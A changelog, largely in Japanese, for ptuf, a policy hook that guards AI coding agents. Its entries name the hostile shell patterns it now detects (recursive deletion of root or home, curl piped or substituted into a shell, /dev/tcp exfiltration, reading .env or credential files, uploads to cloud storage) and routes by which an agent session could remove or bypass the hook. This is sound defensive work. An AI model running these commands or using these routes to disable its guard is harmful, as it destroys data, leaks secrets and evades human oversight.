- shell parser: subshell / brace group / `if` / `for` / `while` / `case` / 関数定義
  (`function` キーワードの有無とも) / `coproc` / `!` / `time` / `exec` / `builtin` を
  解釈し、内側のコマンドを判定する。(#253, #307)
- shell parser: quote されていない `$IFS` / `${IFS}` で word を分割する。(#306)
- shell parser: brace expansion (`{rm,-rf,/}`, `/e{t,}c`) を bash と同じく展開する。
  線形時間かつ byte 予算付き。(#304)
- shell parser: backquote の本文は `\\` / `` \` `` / `\$` を unescape してから再 parse する。(#309)
- shell parser: `sudo FOO=bar CMD`、値を取る short flag で終わる flag cluster (`-u`)、
  `env -P DIR`、`command -v` を正しく peel する。(#311)
- `core.engine.dynamic-eval`: コマンド名が実行時に決まる場合 (`$CMD`, `$(…)`,
  `${X:-rm}`, glob / bracket) を ask にする。(#303, #305)
- destructive-rm: `/./`、home の glob (`~/*`, dot-glob)、`${HOME:?}` / `${X:-/}`、
  long option の省略形、`--interactive=never`、`/home` / `/Users` / `~root` を検出する。
  (#280, #281, #282, #283, #284, #285)
- remote-script-pipe: version 付き interpreter (`python3.12`)、php / PowerShell の stdin、
  httpie、raw socket、`source <(curl …)` / `. <(curl …)` / `eval "$(curl …)"` を検出する。
  (#286, #287, #288)
- sensitive-bash-read: jq / yq / diff、圧縮系コマンド、editor を reader head として扱う。(#292)
- sensitive-path-to-network: ssh の stdin と cloud への upload subcommand
  (`aws s3 cp`, `gh gist create`, `rclone copy` など) を network sink として扱う。(#293, #294)
- secrets catalog に netrc / git-credentials / gnupg / gh `hosts.yml` / azure /
  vault token / key store / `.envrc` / `*.key` を追加。(#291)
- `.env` の境界判定が curl の `@` / `<`、scp の `:` を見るようにした。`.npmrc` /
  `.pypirc` も同じ境界 (加えて `=`) で照合する。(#290)
- git: `git config KEY VALUE` / `git config set` による永続的な bypass
  (`core.hooksPath`, `commit.gpgsign false` など) を `core.git.config-override-bypass`
  で deny する。shell 経由で実行される key は新ルール `core.git.config-exec-command`
  (ask) で扱い、値を内側のシェルとして再 parse する。(#313, #314)
- git: `-f` / `--force` を伴う `branch -d` を branch-delete-force として扱う。(#312)
- git: `git push --prune` を ask にする。(#315)
- self-protection: 保護パスの祖先の削除 / 移動、downloader の出力
  (`curl -o`, `wget -O`)、git pathspec による書き込み (`git checkout` での restore)、
  `cd` の追跡に対応。(#316, #317, #318, #319)
- self-protection: `$PWD` / `$(pwd)`、`$(which X)` / `command -v` / `type -P` による
  lookup、glob の書き込み先を展開し、in-place editor (`sponge`, `patch`, `ed`, `ex`,
  `awk -i inplace`, `perl -i`, `ruby -i`) を writer として扱う。(#320, #321, #322)
- `core.self_protection.binary`: package manager (cargo / npm / pnpm / yarn / bun /
  brew など) による ptuf の install / uninstall / update と、`ptuf update` の
  downgrade を deny する。(#323)
- workspace pack: Bash の reader / writer の file operand を境界と照合する。(#334)
- `url.hostAny`: host を WHATWG と同じく解釈する (`?` / `#` / `\` で authority が
  終わる、scheme なしは https、percent-decode、小文字化、末尾 `.`)。(#329, #330)
- audit の redaction: option 値として渡す credential (`--password`, `--token`,
  `--api-key`, mysql の `-pVALUE`, curl の `-u user:pass`, `docker login -p`,
  `config set <secret key>`)、npm の `npm_…` token、Google の `AIza…` key を伏せる。(#325)
- injection scan: 不正な UTF-8 / NUL の後も走査を続け、不可視文字の catalog を拡充
  (U+034F, Hangul filler, U+206A–206F, U+FFF9–FFFB, U+2028/2029 など)。8 MiB を
  超えるファイルは先頭 1 MiB・末尾 1 MiB・Read の `offset` から 1 MiB を走査する。
  (#326, #327, #328)
- tool の対応範囲: Claude Code の `Grep` を sensitive-read / invisible-chars で Read と
  同等に扱う (#295)。MultiEdit / NotebookEdit を Edit として扱う (#296)。複数パスの
  Read (Kiro / Cursor / Cline の `paths[]`, `operations[].path` など) は全パスを判定する
  (#297)。Cursor の Grep / Delete と Cline の `search_files` を mapping (#298)。
  `command` が文字列でない Bash payload は `core.engine.invalid-payload` で fail-closed
  (#299)。シェル上の `apply_patch` / `applypatch` を patch として扱う (#300)。
- config: project 層の `audit.path` を repo 内に限定し、audit sink は保護対象の
  ファイルを開かない (警告して audit を無効化する)。(#324)
- `ptuf update`: installer の一時ディレクトリを専用の新規ディレクトリ (0700、既存なら
  拒否) にし、release tag を検証する。PowerShell 側の quoting も修正。(#331, #332)
- `scripts/bootstrap-cloud.sh` が installer を実行する前に SHA256 pin を検証する。(#375)

### Fixed
- Windows で `HOME` が無い環境 (PowerShell / cmd から起動した hook) では `USERPROFILE` を
  ホームディレクトリとして使う。従来はユーザ層の config と audit が無効になり、ホーム配下の
  hook 設定が保護されず、`ptuf init` は失敗していた。(#377)
- audit JSONL: 記録中に死んだ ptuf (hook timeout の SIGKILL / ENOSPC) が
  改行なしの断片を残すと、次のプロセスのレコードがその断片に連結され、
  `ptuf audit` から 1 行の invalid として失われていた。writer はロック取得後に
  末尾の断片を改行で閉じてから追記する。TLA+ モデル (`formal/tla/AuditLog.tla`) で検出。
- audit timestamp: 時計が西暦 9999 年を超える場合に日付演算が i32 overflow
  (debug は panic) していた。`9999-12-31T23:59:59Z` に clamp する。
  あわせて西暦 0 年 1–2 月で床除算の補正が二重に掛かっていた日付演算を修正。
  いずれも Kani harness で検出。

### Added
- `core.git.unknown-global-option` (ask): subcommand の前に未知のグローバルオプションが
  あり、subcommand を特定できない git 呼び出し。(#263)
- 形式モデル: TLA+ (`formal/tla/`, `make tla`) と Kani harness
  (`#[cfg(kani)]`, `make kani`) を追加し、nightly の `formal` job で実行する。
- `core.network.download-then-exec` (ask): 1 コマンド内での download と実行を検出する
  (curl の short option cluster を含む)。(#289)
- `core.git.config-exec-command` (ask): `core.sshCommand` / `core.pager` /
  `core.editor` / `core.fsmonitor` / `credential.helper` / `diff.external` / textconv /
  filter / `gpg.program` / `sequence.editor` / `pager.*` / `!` alias など、git が
  shell 経由で実行する key の設定を検出する。(#314)
- `ptuf check --json` は `{"decision","ruleId","reason"}` を、`ptuf plugin check --json` は
  `{"plugin","source","passed","failed","cases":[...]}` を出力する。(#333)
- Claude Code plugin marketplace (`.claude-plugin/marketplace.json`, `plugins/ptuf`)。
  PreToolUse hook で `ptuf hook claude-code` を呼び、バイナリが無い場合は fail-closed。(#389)
- bypass challenge のドキュメントページ。(#390)

### Changed
- 開発 / CI: `mutants-diff` を PR の blocking gate にした (`scripts/mutants-diff.py`)。
  nightly 失敗時に追跡 issue を起票する `nightly-issue` job、`make test-scripts`、
  CODEOWNERS、`docs/repository-settings.md` を追加。(#375)
- 開発 / CI: SemVer gate の比較基準を直近の release tag にした
  (`scripts/semver-baseline.sh`)。(#277)
- 開発 / CI: audit workflow を `cargo deny check advisories` に統一し
  `.cargo/audit.toml` を削除。未配線の `.claude/ptuf-hook.sh` を削除。(#376)
- 開発 / CI: GitHub が廃止した `macos-14` イメージから `macos-15` に移行。
  CI の `test` matrix に加え、cargo-dist 0.31.0 の既定で `macos-14` に載る
  `aarch64-apple-darwin` の release ビルドも `dist-workspace.toml` の
  `github-custom-runners` で `macos-15` に固定した。
- README の highlights を更新し、install 手順の pin を v0.7.0 に更新。(#387, #388)
- テストの安定化: ETXTBSY の retry (#373)、root 実行時に読めない audit の
  テストを skip (#335)。

## [0.7.0] - 2026-10-21

### Changed (BREAKING)
- 無印 `kiro` alias の解決先を Kiro v3 adapter に変更 (opencode v2 と同じ扱い)。
  kiro-cli 2.x の既定 V2 engine を使う場合は `ptuf init kiro-v2` を明示する。
  auto-detect も v3 を install する。
- 公開 API: `HookAgent::Kiro` を `HookAgent::KiroV2` に改名し `HookAgent::KiroV3` を追加。
  `KiroInitOptions` に `root: Option<PathBuf>` を追加し `Copy` を外した。
- `rules::remote_pipe`(`RemoteScriptPipe`)を削除。`static RULES` に載らない
  テスト専用 oracle で、本番の判定は DSL 版 `core.network.remote-script-pipe`
  (`src/rules/builtins.yaml`)が行っていた。パリティ PBT は DSL への直接
  アサーションに置き換え、回帰は `tests/bypass/corpus.jsonl` が守る。(#209)
- 機密 path 分類器を `facts::sensitive` の `PROBES` 1 系統に統合。
  `rules::patterns` の `SENSITIVE_PATH` / `SENSITIVE_NEEDLES` を削除し、
  `matches_sensitive_path` は新設の短絡版 `sensitive::matches` へ委譲する
  薄い adapter になった。2 実装の等価性を縛っていた PBT 群は、実装が 1 つに
  なったため削除 (engine レベルの surface 間パリティ検証は継続)。(#210)
- 各 adapter の `pub fn detect_binary()` (8 個) を削除し、共有実装を
  `init::detect_binary()` として公開。`init::claude_code::detect_binary()` 等を
  呼んでいる下流は `init::detect_binary()` に置き換える必要がある。(#219)
- 公開 enum `cli::HookAgent` の variant `Opencode` を `OpencodeV1` に改名し、
  v2 adapter 用の `OpencodeV2` を追加した。`Opencode` を網羅 `match` や
  構築で名指ししている下流は更新が必要。
- `config::merge::merge` が `Result<Config, ConfigError>` を返す。
  allowlist / version の検証失敗を伝播する。
- `AuditRecord` と `engine::Outcome` に `allowlist_ids: Vec<String>` フィールドを追加。
  構造体リテラルを書いている下流は更新が必要。
- `ConfigError` に `Allowlist` / `Version` variant を追加。網羅 `match` している
  下流は更新が必要。
- `cli::Command` に `Audit(AuditOptions)` variant を追加。
  `Command` は `#[non_exhaustive]` ではないため、この enum を網羅 `match`
  している下流ライブラリ利用者は更新が必要。

### Removed (BREAKING)
- `ProtectedPaths::classify_input_with_paths` /
  `ProtectedPaths::classify_input_with_paths_pair` — 4 段あった
  `classify_input` の wrapper 連鎖を、facts 抽出を自前で行う
  `classify_input` と engine 向けの `classify_input_prepared` の 2 本に
  集約した。中間 2 本はどこからも呼ばれていなかった。(#216)
- `self_paths::discover_repo` — `config::repo::discover` の 1 行 wrapper。
  本番の呼び出し元は全て `config::repo::discover` を直接使っている。(#216)
- `init::kiro::install` — CLI は `install_with_report` のみを使っており、
  kiro 固有の報告 (`KiroInstallExtras`) を捨てるだけの wrapper だった。
- `init::codex::default_home_hooks_path` / `default_home_config_path` —
  クレート内外から未参照。
- `init::kiro::DEFAULT_CACHE_TTL_SECONDS` を非公開化 (agent skeleton の
  生成内部でのみ使用)。(#221)
- feature `testing` と公開モジュール `ptuf::testing` を削除。proptest の
  strategy 群 (`src/testing/proptest.rs`) は `#[cfg(test)]` の crate 内
  モジュールになり、公開 API からも出荷バイナリからも消えた。
- `proptest` は optional dependency をやめ dev-dependency のみになった。
- 未参照の strategy `bash_with_quoting` を削除。(#215)
- crate 外から参照されていない非テスト `pub` 項目を一掃した。`src/` 配下
  (`src/main.rs` と `src/testing/**` を除き、末尾の `#[cfg(test)] mod tests` を
  切り落として数えた `pub fn|struct|enum|trait|type|const|static|mod|use` 宣言)
  は 482 → 158 件になり、`cargo-semver-checks` が守る公開 API は
  `src/lib.rs` の re-export (`Decision` / `aggregate` / `Engine` /
  `EngineError` / `Outcome` / `Facts` / `HookInput` / `decide` /
  `try_decide`)、`fuzz/` が叩く信頼境界 (`config::yaml::parse_str` /
  `config::merge::merge` / `plugin::load_str` / `facts::shell::parse` /
  `cli::fuzz_copilot_parse` / `cli::fuzz_opencode_parse`)、および
  `tests/` / `benches/` が使う範囲に縮小した。
- `AuditRecord::build` — 0.6.0 から deprecated だった builder shim。
  `AuditRecord::builder` を使う。
- `InitError::UnknownAgent` — 構築箇所が無い variant。agent 名の検証は
  `cli::ParseError::UnknownAgent` が担う。
- `facts::path::extract` の production 版 — 単一パス形は test だけが使うため
  `#[cfg(test)]` に落とした。production は `extract_all` を通る。
- `LoadedPlugin::rule_count` / `PluginSet::rule_count` — `rules.len()` /
  `rules().count()` と同値の重複アクセサ。呼び出し側をそちらに寄せて削除した。
- `facts::sensitive::classify` を `#[cfg(test)]` に落とした。buffer を取る
  `classify_into` の `Vec` 版で、production からは呼ばれていない。
- `hook_output::opencode::OpencodeHookResponse` — `PiHookResponse` の未使用 alias。(#217)

### Added
- Kiro CLI v3 hook adapter (`ptuf hook kiro-v3` / `ptuf init kiro-v3`)。
  V3 の standalone hook 文書 `.kiro/hooks/ptuf.json` (`version: "v1"`,
  `trigger: "PreToolUse"`, 既定 global、`--workspace-only` / `--scope local` /
  `--root` で workspace) を idempotent に管理し、V3 tool ID (`execute_bash` /
  `read_file` / `fs_write` / `str_replace` / `delete_file` / `mcp_<server>_<tool>` 等)
  を canonical tool に正規化する。`Ask` は native の
  `permissionDecision: "ask"` envelope で返す (demote しない)。
  仕様は kiro.dev の V3 hooks 移行ガイドと kiro-cli 2.33.0 同梱 engine で確認。
- **OpenCode v2 adapter** — OpenCode v2 は plugin API を破壊的に変更し
  (`@opencode-ai/plugin` + `tool.execute.before` →
  `@opencode/plugin` + `Plugin.define({ id, setup })` +
  `ctx.tool.hook("execute.before", …)`)、v1 plugin は v2 host でロードされない。
  ptuf は両世代を同梱し versioned token で選ぶ: `ptuf init opencode-v2` /
  `ptuf hook opencode-v2` が v2 API、`ptuf init opencode-v1` /
  `ptuf hook opencode-v1` が v1 API。無印 `opencode` は **最新世代 (現在 v2)
  への floating alias** で、既存の `ptuf init opencode` / `ptuf hook opencode`
  もそのまま v2 に解決される。世代は install 先ではなく plugin の中身が持ち、
  両世代とも managed path `plugins/ptuf.ts` に書き込むため host がロードする
  ptuf plugin は常に 1 つ。書き込む spawn token は versioned に固定したので、
  既存 install が ptuf upgrade で世代を勝手に変えることはない。監査名は
  両世代とも `"opencode"`。
- audit record に `allowlistIds` (`string[]`) を追加。allowlist が rule を
  抑止した全件を最終 decision に関わらず残す。`allowlistId` は後方互換のため
  `Allow` 時の先頭 1 件のまま。
- `ConfigError::Allowlist` / `ConfigError::Version`。allowlist `when` /
  `expiresAt` と未対応 `version` の load 時検証失敗を表す。
- `PluginSet::try_push` — rule id を builtin / 既存 plugin と照合してから追加。
- **`kiro-v2` agent token** — Kiro CLI の hook 仕様が v3 で変わるため、
  adapter 世代ごとに versioned token を持たせた。現行 adapter は
  `ptuf init kiro-v2` / `ptuf hook kiro-v2`。無印の `kiro` は
  **最新 Kiro adapter を指す floating alias** で、v3 adapter が入れば
  `ptuf init kiro` はそちらへ追従する (今日の契約に固定したい場合は
  `kiro-v2` を明示する)。未知の `kiro-v3` は該当 adapter が入るまで reject する。
  監査名は世代をまたいで `"kiro"` のまま。
- **`ptuf audit`** — 監査 JSONL の read-only 閲覧 CLI (`--path` /
  `--decision` / `--rule` / `--tool` / `--since` / `--limit` / `--stats`)。
  書き込み経路は変更しない。`--json` の `records` は元 JSON object を保持し、
  text 出力は C0 / DEL / C1 / BiDi を escape する。
- `apply_patch` の added 行 (`+` prefix) を content lane で PEM スキャン
  (`facts::patch::added_content`)。非機密 path 宛 patch への PEM 埋め込み bypass
  (ADR 0001 known limitation) を解消。
- Cline adapter が `patch` / `patchText` / `content` を `command` へ正規化
  (OpenCode `reshape_patch` と同等)。Cline 経由 apply_patch の path / content
  空振りを修正。

### Changed
- テスト用の環境変数ダブルを `config::scope::MapEnv`
  (`#[cfg(test)] pub(crate)`) 1 個に集約。`facts::path` / `self_paths` /
  `config::scope` / `update::exe` / `init::opencode` に散っていた同型の
  `MapEnv` 5 定義と、`init` の `EmptyEnv` / `XdgEnv` を削除した。公開 API に
  影響はない。(#212)
- 6 つの agent adapter (`copilot` / `kiro` / `cline` / `cursor` / `pi` /
  `opencode`) の入力正規化を `src/cli/input_helpers.rs` に集約。個別の
  `*InputError` enum 6 種を単一の `InputError` に統合し、`sanitize_tool_name` /
  `normalize_at_mcp` / `decode_args` / `first_string` の重複実装を共有化した
  (crate 内部のみ、公開 API 変更なし)。空 tool name のメッセージは
  `hook payload tool_name must not be empty` に統一。cline / kiro の
  `tool_input` も共有 `decode_args` 経由となり、JSON 文字列として渡された
  object を展開するようになった (従来は `raw` キーに素通し)。(#222)
- init adapter 9 種に複製されていた atomic write ヘルパ (`mkdir -p` →
  temp file → `rename`) を `init::write_atomically_at` 1 箇所に集約。
  各 adapter の `write_atomically` / `write_json_atomically` /
  `write_toml_atomically` / `write_executable_atomically` と
  `sibling_temp_path` ラッパを削除し、`write_install_bytes` /
  `write_install_json` を直接呼ぶ。
- 権限ビットだけが違った `write_secure` (0600) / `write_executable` (0700)
  を `FileMode` を取る単一の writer に統合。書き込まれるモードは従来と同一。(#218)
- init adapter 間でコピーされていた JSON hook 操作ヘルパを
  `src/init/json.rs` に集約。`read_hooks` / `read_settings` /
  `read_agent_config` の共通部分は `json::read_or_default` /
  `json::read_object` に、`ensure_object` / `ensure_array` /
  `ensure_version` は 1 実装に、5 箇所の `append_hook` に共通していた
  `hooks.<event>` 配列の掘り下げは `json::hook_array` になった。
  生成される JSON とエラーメッセージは従来と同一。(#219)
- 内部の `AdapterRunReport` を struct から enum (`Simple` / `Kiro`) に変更。
  kiro 専用フィールドを共通型から外し、`src/cli/run.rs` の `kiro: None` ×11 を
  解消した。
- `init::claude_code::install` が同一の `InstallOutcome` literal を 3 回
  構築していたのを 1 箇所に集約。(#221)
- `tests/{engine,rules,cli_parse,filter}_proptest.rs` を
  `src/testing/{engine,rules,cli_parse,filter}_pbt.rs` に移動し unit test 化。
  `[[test]] required-features = ["testing"]` の付け忘れでテストが黙って
  skip される状態を解消した。Makefile / CI / docs の `--features testing`
  指定 (10 箇所) も削除。(#215)
- lib テストの CWD 競合を解消: プロセス CWD を読むテストも `CwdGuard` と
  同じ `CWD_LOCK` を取るようにした (PBT が同一バイナリに移り並列度が
  上がったことで顕在化した flake)。(#215)
- `unreachable_pub = "deny"` を有効化 (`Cargo.toml [lints.rust]`)。内部項目に
  付いた inert な `pub` が再び増えるのを止める。この lint は *モジュール鎖が
  crate 内に閉じている* 項目しか見ないため、公開 API に属さない module 宣言は
  `pub(crate) mod` に落とし、lint が実際に効く状態にした。`unreachable_pub` と
  方向が衝突する `clippy::redundant_pub_crate` (nursery) は `allow` にした。
- 内部専用だった module 宣言を `pub(crate) mod` に降格した
  (`hook_input` / `init` / `reason` / `self_paths` / `update`、および
  `audit` / `config` / `facts` / `plugin` / `rules` / `hook_output` 配下の
  子モジュール)。`pub` のまま残したのは `src/lib.rs` の re-export 経路と
  `fuzz/` / `tests/` / `benches/` が名指しする
  `audit::record` / `facts::shell` / `plugin::dsl` / `config::yaml` /
  `config::merge` のみ。
- `plugin::runner::run_str` を `#[cfg(test)]` に移し、独自の YAML パースを
  やめて production と同じ `plugin::load_str` 経由に統一した。test fixture も
  `apiVersion` / `kind` / 予約 id の検証を通る。`run` と `run_str` は
  `run_loaded` で本体を共有する。(#217)
- RFC3339 formatting/parsing no longer depends on the `time` crate.
- `make check` installs only `cargo-deny`; tarpaulin / fuzz / mutants /
  semver-checks stay on their own targets.
- Unused `benches/perf.rs` + `divan` removed.
- **Kiro agent JSON に書き込む hook command が `ptuf hook kiro-v2` になった。**
  無印 `kiro` が最新版 alias になったため、`ptuf hook kiro` と書かれた既存の
  hook 行は ptuf を upgrade した時点で v3 adapter へ黙って切り替わってしまう。
  これを防ぐため書き込む形を versioned に pin し、旧 ptuf が書いた
  `ptuf hook kiro` entry は次回 `ptuf init` で **その場で書き換える**
  (重複 append はしない)。書き換えが走ったファイルは `AlreadyPresent` ではなく
  `Installed` として報告される。

### Fixed
- ラベル無しの PKCS#8 PEM ヘッダ `-----BEGIN PRIVATE KEY-----` が機密分類器を
  すり抜けていた問題を修正。audit redactor 側 (ラベル任意) と分類器側
  (ラベル必須) でパターンが食い違っていたのが原因で、分類器統合に伴い
  `PEM_PRIVATE_KEY_{BEGIN,END}` の単一定義へ収斂させた。(#210)
- allowlist `when` の DSL コンパイル失敗が無条件 allowlist に化ける fail-open
  を解消。不正 `when` / 不正 `expiresAt` / `version != 1` は policy-load-failed
  (issues #202)。
- `path.filePathPrefixAny` が未正規化文字列 prefix 比較だったため `..` /
  symlink / 部分一致で allowlist を広げられた問題を、path と prefix の両方を
  正規化 + `Path::starts_with` に変更して修正 (issue #203)。prefix の
  祖先 alias (`/tmp` → `/private/tmp`) は辿るが、最終成分の張り替え
  symlink は辿らず allowlist 拡大を防ぐ。
- plugin 間 / plugin と builtin の rule id 衝突を load 時に reject。
  `is_hard_deny_rule_id` は同 id のどれかが `hardDeny` なら true にし、
  monitor 降格の first-wins 抜けを塞ぐ (issue #204)。
- config の `plugins[].path` / `audit.path` が home 展開も config ファイル基準の
  相対解決もしなかった問題を修正 (issue #205)。
- `overridable: false` の rule が `packs.<prefix>.enabled: false` で消えていた
  非対称を、rule override と同じ `is_overridable` 判定に揃えて修正 (issue #206)。
  allowlist ヒットは `includeAllowed: false` でも audit に残る。
- Nested prefix wrappers (`sudo env …`) are unwrapped for every rule and
  the plugin DSL, not only `core.git` / `destructive_rm`.
- `core.project_hygiene` reuses `core.git` matchers, so
  `git -c key=val reset --hard` is denied on a protected branch.
- Pi hook template now caps captured output, SIGKILLs a hung hook, and
  rejects decision/exit-code inconsistency (parity with OpenCode).
- CI `msrv` job installs Rust 1.93.0 instead of rebuilding stable.

### Security
- `core.self_protection.kiro-settings` が `.kiro/hooks/ptuf.json` と起動時に実在する
  `.kiro/hooks/*.json` (repo / `$HOME`) も保護し、その `PreToolUse` command が
  参照する実行ファイルを `core.self_protection.hook-script` の対象に加えた。
- `ptuf hook kiro-v2` が V3 engine の `PreToolUse` payload (V3 engine は legacy
  agent JSON の hook にも V3 形を送る) を全件 fail-closed で拒否せず、V3 語彙で
  正しく判定するようにした。
- OpenCode v2 の native `shell` tool を `Bash` に正規化し、シェル規則が
  適用されず `git reset --hard` 等を許可していた問題を修正。実 v1.19.3 /
  v2.0.32 のホスト検証で再現し、callback 回帰テストも実際の世代別 tool 名に更新。
- `RUSTSEC-2024-0449`(`unsafe-libyaml` unmaintained、`serde_yaml_ng` 経由で
  推移的に取得)を `deny.toml` と `.cargo/audit.toml` の `advisories.ignore`
  に追加。unmaintained advisory であって既知の脆弱性ではなく、`cargo-audit` /
  `cargo-deny` の security gate が恒常的に赤になっていたため明示的に受理する。
- `core.self_protection.cursor-settings` / `core.self_protection.cline-settings`
  を追加。対応 8 host のうち Cursor と Cline だけ hook 登録が自己保護の対象外で、
  guarded session が `.cursor/hooks.json` の削除・書き換えや Cline の
  `PreToolUse` wrapper (`.clinerules/hooks/` / `~/Documents/Cline/Hooks/`) の
  上書きで ptuf hook を外せていた。あわせて `.cursor/hooks.json` の
  `preToolUse` command が参照する実行ファイルを `core.self_protection.hook-script`
  の対象に加えた。

## [0.6.0] - 2026-08-12

### Changed (BREAKING)
- `facts::shell::Argv` に公開フィールド `subst_argv: Vec<Argv>` を追加
  (ADR 0008)。既存の `Argv { … }` 構造体リテラルは更新が必要。
- `PluginError` に `ReservedRuleId` / `DuplicateRuleId` variant を追加。
  `PluginError` は `#[non_exhaustive]` ではないため、この enum を網羅 `match`
  している下流ライブラリ利用者は更新が必要。

### Changed
- builtin rule の DSL 統合スライス 1 (ADR 0004): `core.network.remote-script-pipe`
  を `src/rules/builtins.yaml` (plugin DSL) から提供するように変更。reason /
  remediation / rule id / hardDeny / severity は旧 Rust 実装と wire 互換。旧
  実装 (`rules::remote_pipe::RemoteScriptPipe`) はパリティ oracle として残置。

### Fixed
- `core.secrets.sensitive-read` の書き込み本文スキャンを data-bearing shape
  (PEM blob) のみに限定 (`classify_content_into`)。手順書等のドキュメントが
  `~/.aws/credentials` や `*.tfstate` を含む ARN に言及しただけで Write が
  hard-deny される false positive を解消。書き込み**先** path・Bash・URL の
  分類は従来どおり全 shape を対象とする。

### Added
- STRIDE 脅威モデル (`docs/design/threat-model.md`) と `SECURITY.md` の
  No Telemetry / Threat Model 節。
- CI MSRV job を `cargo check` から release build + test harness compile +
  `cargo doc` に拡張 (公開 MSRV ピンが実ビルド可能であることを保証)。
- Process substitution (`<(…)` / `>(…)`) 本体を `Argv.subst_argv` へ
  re-parse (ADR 0003 C / issue #162)。`bash <(curl …)` と
  `bash -c "$(curl …)"` を `remote-script-pipe` が Deny。subst 再帰は
  fresh `seen_from` で `echo <(curl) | bash` の漏洩 FP を防ぐ。
- Command substitution (`$(…)` / backticks) 本体の bounded re-parse。
  `echo $(cat .env)` を `sensitive-bash-read` が Ask する (issue #161)。
  `Bash::commands()` は `subst_argv` も flatten する。悲観モードは
  budget 超過時の backstop として維持。
- 外部 plugin の rule id 検証: `core.` prefix の予約 (`ReservedRuleId`) と
  同一 plugin 内の id 重複 (`DuplicateRuleId`) を load 時に reject。
- `builtins.yaml` のコンパイル失敗 (構造的に到達不能、テストで pin) 時は
  deny-everything の fail-closed sentinel (`core.engine.builtin-load-failed`)
  に縮退。

### Security
- DSL 版 remote-script-pipe は fetch 側でも権限 wrapper の unwrap と
  `inner_argv` 再帰を行うため、旧実装が見逃していた
  `sudo curl … | sh` / `bash -c 'curl …' | sh` を新たに deny
  (`tests/bypass/corpus.jsonl` に must_catch として追加)。

## [0.5.0] - 2026-07-03

### Changed (BREAKING)
- `HookAgent` に `Opencode` variant を追加。
- `InitOptions` に `opencode: OpencodeInitOptions` field を追加。
- `ProtectedKind` に `OpencodeSettings` variant を追加。
- `ProtectedPaths` に `opencode_settings` field を追加。

### Added
- **OpenCode adapter** — `ptuf hook opencode` and `ptuf init opencode` install a
  managed TypeScript plugin under `plugins/ptuf.ts` (global XDG config or local
  `.opencode/`). Native tool names are normalised in `src/cli/opencode_input.rs`;
  Ask decisions demote to Deny because OpenCode cannot reliably prompt from
  `tool.execute.before`.
- **npm distribution** — `@watany-dev/ptuf` ships a zero-install-script JavaScript
  shim plus optional native platform packages for npm / npx users.

## [0.4.1] - 2026-06-29

### Fixed
- Pi Coding Agent extension template now targets the current package/API,
  uses Node child process spawning instead of Bun-only APIs, reads the current
  event input shape, and returns Pi's expected block reason fields.
- Sensitive-path network exfiltration checks now deny `/dev/tcp` and
  `/dev/udp` redirections without panicking.
- Self-protection path extraction now treats `sed` as a writer command.

## [0.4.0] - 2026-06-29

### Changed (BREAKING)
- `HookAgent` に `Pi` variant を追加。
- `InitOptions` に `pi: PiInitOptions` field を追加。
- `ProtectedKind` に `PiSettings` variant を追加。
- `ProtectedPaths` に `pi_settings` field を追加。

### Added
- **Pi Coding Agent** host adapter: `ptuf hook pi`, `ptuf init pi`, Rust
  input normalisation (`pi_input.rs`), TypeScript extension template,
  self-protection for `.pi/` paths, and auto-detect via `~/.pi/agent/` or
  `<repo>/.pi/`.

## [0.3.0] - 2026-05-31

### Changed (BREAKING)
- `HookAgent` に `Cursor` variant を追加。
- `InitOptions` に `cursor: CursorInitOptions` field を追加。

### Added
- Cursor hook runtime adapter (`ptuf hook cursor`) と `ptuf init cursor`
  (repo-local / global `.cursor/hooks.json`、`--scope` / `--root` /
  `--hooks` flag)。

## [0.2.0] - 2026-05-28

### Changed (BREAKING)
- `ptuf init kiro` の default 動作を変更: `<repo>/.kiro/agents/*.json`
  と `$HOME/.kiro/agents/*.json` の **すべて** に PreToolUse hook を
  注入する方式に切り替えた。これまでの「専用 `ptuf-guarded.json` を
  一つ作るだけ」の挙動は、`chat.defaultAgent` 等で別 agent を選ぶ
  ユーザーをサイレントに bypass していたため。legacy の単独作成は
  `--new-agent` flag で残置。scope 制限用に `--workspace-only` /
  `--global` を追加。`<scope>/.kiro/settings/cli.json` の
  `chat.defaultAgent` が同 scope に存在しない agent JSON を指している
  場合は `InitError::Schema` で fail-closed。`.kiro/agents/*.md` は
  patch 対象から除外。
- `init::kiro::TargetPaths` の構造変更:
  `{ agent_config_path: PathBuf }` → `{ agent_config_paths:
  Vec<ResolvedAgent>, skipped_non_json: Vec<PathBuf>,
  default_agent_names: Vec<KiroDefaultAgentReport> }`。
- `init::kiro::resolve_paths` に必須引数 `&KiroInitOptions` を追加。
- `init::kiro::install` の `&TargetPaths` 意味論を単一 path から多 path
  に変更 (signature 同型のまま受け取る struct shape が変わる)。
- `init::kiro::TargetPaths` の field を `pub(crate)` に降格 (struct
  自体は `pub` 維持の opaque handle)。embedded user は `resolve_paths`
  の戻り値を `install` にそのまま渡せれば足りるので、内部 field を
  直接読む API contract は外す。
- `core.self_protection.kiro-settings` の対象を `.kiro/agents/ptuf-
  guarded.json` 単独から `<repo>/.kiro/agents/*.json` + `$HOME/.kiro/
  agents/*.json` (起動時に列挙された実在 `*.json`) に拡張。`ptuf init
  kiro` の default mode で patch される全 agent JSON が self-protection
  の対象になる。空ディレクトリでは `kiro_settings` は空のまま (rule は
  発火しない)。

### Added
- `init::kiro` の新規 pub items: `KiroMode`, `ScopeFilter`,
  `KiroInitOptions`, `FALLBACK_AGENT_NAME`。kiro 固有の reporting 型
  (`Scope` / `ResolvedAgent` / `KiroDefaultAgentReport` /
  `KiroInstallExtras`) は CLI 内部 (`pub(crate)`) に閉じ込め、
  `pub fn install` の戻り値は pre-kiro と同じ素の `InstallOutcome`。
  CLI dispatcher は `pub(crate) fn install_with_report` 経由で extras
  を受領する。
- `ptuf init` の Kiro 専用 flag: `--new-agent` (legacy 単独 agent 作成)、
  `--workspace-only` (`<repo>/.kiro/agents/` のみ patch)、`--global`
  (`$HOME/.kiro/agents/` のみ patch)。

## [0.1.1] - 2026-05-18

### Added
- New rule `core.injection.invisible-chars` (pack `core.injection`,
  default-enabled). Statically inspects the *contents* of files an agent
  is about to read — `Read`/`Edit`, path-bearing MCP tools, and Bash
  reader heads (`cat`, `head`, …) — and returns `Ask` when it finds
  characters invisible to a human reviewer: zero-width/invisible
  Unicode, BiDi controls (Trojan Source), Unicode Tag chars (ASCII
  smuggling), and C0/C1 control bytes. This is the first ptuf rule that
  opens the target file during evaluation; I/O is best-effort and
  fail-open (missing/binary/non-UTF-8/oversize files pass through),
  scanning at most the first 1 MiB. `Write`/`apply_patch` are out of
  scope. See `docs/design/policy-packs.md` "core.injection".
- Homebrew tap distribution wired into `dist-workspace.toml` and
  `.github/workflows/release.yml` via the new `publish-homebrew-formula`
  job. `brew install watany-dev/tap/ptuf` becomes available on the next
